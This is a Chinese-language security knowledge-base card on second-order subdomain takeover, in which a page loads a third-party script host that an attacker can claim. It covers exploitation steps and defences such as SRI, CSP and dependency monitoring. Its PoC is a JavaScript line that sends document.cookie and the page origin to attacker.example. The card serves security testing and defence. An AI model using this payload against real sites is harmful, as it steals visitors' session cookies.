---
id: web-generic-xss-second-order-subdomain-takeover-thirdparty-script
title: 二阶子域名劫持（坏链劫持）：目标页面引用的第三方脚本子域可被接管，声明后以目标源执行任意 JS 形成存储型 XSS
type: scenario
domain: web
path: web/generic/xss
technique: second-order-subdomain-takeover-thirdparty-script-xss
tags:
- subdomain-takeover
- xss
- stored-xss
- third-party-script
- supply-chain
- dns
- script-src
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1436
  verified_at: '2026-12-20T19:20:13+08:00'
  notes: 已对照原文与图 04 核对：二阶子域名劫持（坏链劫持）定义、『检查源码并扩展到目标依赖的所有主机』原则、DevTools 中 <script src="//subdomain.example.com/script.js"> 示例、形成存储型 XSS 的结论均与原文一致；原文未给端到端利用记录，卡内已注明按 SRI/CSP 通用前提推演；dedup_review 与第三方 JS 域名抢注卡（web-generic-third-party-js-domain-takeover-night-redirect）区分成立（未实测）
url: /docs/web/generic/xss/web-generic-xss-second-order-subdomain-takeover-thirdparty-script/
draft: false
kb_aliases:
- 二阶子域名劫持
- 坏链劫持
- second-order subdomain takeover
- bad link hijacking
- 第三方脚本子域接管
- 第三方 JS 子域劫持 XSS
- 外部脚本依赖接管
---

## 一句话结论

不必只盯着目标自己的子域：只要目标页面从某个可被接管的第三方主机加载资源（典型是 `<script src="//subdomain.example.com/script.js">`），攻击者接管该主机后在原路径返回任意 JS，这段脚本就会在目标页面的源（origin）下执行，形成对所有访客生效的存储型 XSS。原文把这种「被劫持的子域未必属于目标、但能向目标站点提供内容」的情况称为二阶子域名劫持（坏链劫持）。

## 原理

- **外部脚本以页面源执行**：浏览器加载跨域 `<script src>` 不受同源读取限制，脚本在嵌入页面的源下运行，可读写该源的 DOM、非 HttpOnly Cookie、localStorage，并以受害者身份发起带凭证请求。
- **被引用的主机可能不归目标所有**：目标页面常引用第三方统计、客服、分享、CDN、营销等脚本；这些主机同样可能有悬空 DNS（子域仍指向已释放的 SaaS/云资源）或废弃域名被抢注，从而被接管。
- **二阶含义**：漏洞点不在目标主域本身，而在目标页面所依赖的外部主机。攻击者接管该主机后，可以在页面引用的路径（如 `/script.js`）部署 JS；由于引用写在目标页面源码里，每次加载都会执行——等价于持久化（存储型）XSS。
- **原文的侦察原则**：「我不会把自己束缚在目标主机的子域上。我会通过检查源代码并扩展活动范围到目标所依赖的所有主机上来寻找可被劫持的子域。」并提醒：劫持了一个子域后，值得投入时间检查是否有其他页面从你的子域导入资源。
- **前提与边界**：页面未用 SRI（`integrity` 哈希）固定脚本内容；CSP 未阻断该来源（若 CSP 白名单恰好放行该子域，反而更容易，见关联）；攻击者需能接管该主机（见核心卡）。
- **示例（原文截图）**：目标 `example.com` 的页面 HTML 中出现 `<script src="//subdomain.example.com/script.js"></script>`（协议相对 URL）——即页面依赖的 `subdomain.example.com` 成为劫持面。

## 触发条件

- 目标页面（或会被反复访问的页面）通过 `<script src>`（也可包括 CSS、JSONP、iframe 等可执行/可渲染资源）引用了第三方主机。
- 该第三方主机可被攻击者接管或控制（悬空 DNS 重新声明、废弃域名抢注、云资源回收等）。
- 页面未启用 SRI，CSP 未阻断该来源（或恰好允许该来源）。
- 攻击者从页面源码即可获得被引用的路径；接管后可在该路径返回任意内容。

## 利用步骤

1. 枚举并查看目标页面源码（view-source / DevTools / 爬虫），收集所有外链资源的 hostname，尤其是 `<script src>`（包括 `//host` 协议相对写法）、`<link>`、iframe、图片、统计上报地址。
2. 把「目标自有子域」之外的依赖主机也纳入检查：逐个查 DNS 记录、判断是否悬空、能否被重新声明（判定方法见核心卡）。
3. 发现可接管的依赖主机后，记录目标页面引用的具体路径（如 `/script.js`）；接管该主机/域名。
4. 在对应路径部署攻击者 JS（先做无害证明，如 `alert(document.domain)` 或把 `location.origin`、`document.domain` 回传到自建端点），刷新目标页面确认脚本以目标源执行。
5. 在授权范围内扩大验证：读取非 HttpOnly Cookie、页面敏感数据、CSRF token 等，或结合父域 Cookie 写入做会话固定（见关联）。
6. 报告时给出：引用该脚本的目标页 URL、被引用 host、接管证据（DNS/声明/页面截图）、脚本在目标源执行的证明。

## PoC

目标页面源码（原文截图所示结构）：

```html
<script src="//subdomain.example.com/script.js"></script>
```

接管 `subdomain.example.com` 后，在其 `/script.js` 返回（示意，未执行）：

```js
// 证明脚本在目标页面源下执行并把结果回带
(new Image()).src = 'https://attacker.example/x?o=' +
  encodeURIComponent(location.origin + '|' + document.domain + '|' + document.cookie);
```

说明：原文截图只展示 DevTools 中目标页面存在 `<script src="//subdomain.example.com/script.js">` 引用，并以文字说明会形成存储型 XSS，未给出真实外部站点的端到端利用记录；能力边界按 SRI/CSP 等通用前提推演。

## 变体与关联

- **第三方 JS 域名抢注投毒（真实事件形态）**：[[web-generic-third-party-js-domain-takeover-night-redirect]]——废弃第三方组件域名被他人接管后，引用页面执行恶意脚本；与本卡同属「第三方脚本源被接管 → 目标页面执行攻击者 JS」，区别是其入口是域名过期/抢注而非子域悬空声明。
- **核心接管手法**：[[web-generic-subdomain-takeover-dangling-dns-saas-custom-domain-claim]]。
- **CSP 白名单关联**：若 CSP 白名单包含该依赖子域，`<script src>` 被策略放行 [[web-generic-xss-csp-whitelist-hijacked-subdomain-script]]；CSP 通配子域白名单绕过 [[web-generic-xss-csp-wildcard-subdomain-hex-ip-host-bypass]]、[[web-generic-xss-csp-wildcard-subdomain-thirdparty-saas-jsonp]]。
- **接管后的父域 Cookie 写入**：[[web-generic-auth-cookie-subdomain-takeover-parent-domain-cookie-plant]]。
- **边界**：有 SRI 且哈希不匹配时脚本不执行；CSP 未放行该 host 时脚本被拦；接管不了依赖主机则无解；HTML 注入点本身的 CSP nonce 限制也需考虑。

## 检测与防御

- **资产清单**：定期从页面源码、前端构建产物、CDN 日志中提取全部第三方脚本源，纳入子域/依赖域名监控（DNS 变化、WHOIS 到期、证书透明度）。
- **去除无用依赖**：不再使用的第三方脚本立即删除引用；必须保留时自托管、固定版本并加 SRI（`integrity`）；CSP 用 nonce/hash + `strict-dynamic`，避免宽泛的子域白名单。
- **监控**：对依赖域名做解析与内容监控；CT 日志告警；第三方脚本完整性校验；定期针对依赖主机做 takeover 扫描。
- **检测信号**：外链脚本 host 变成第三方默认页/404 或内容变化；依赖域名 WHOIS 主体变更；页面开始请求陌生 JS 路径。
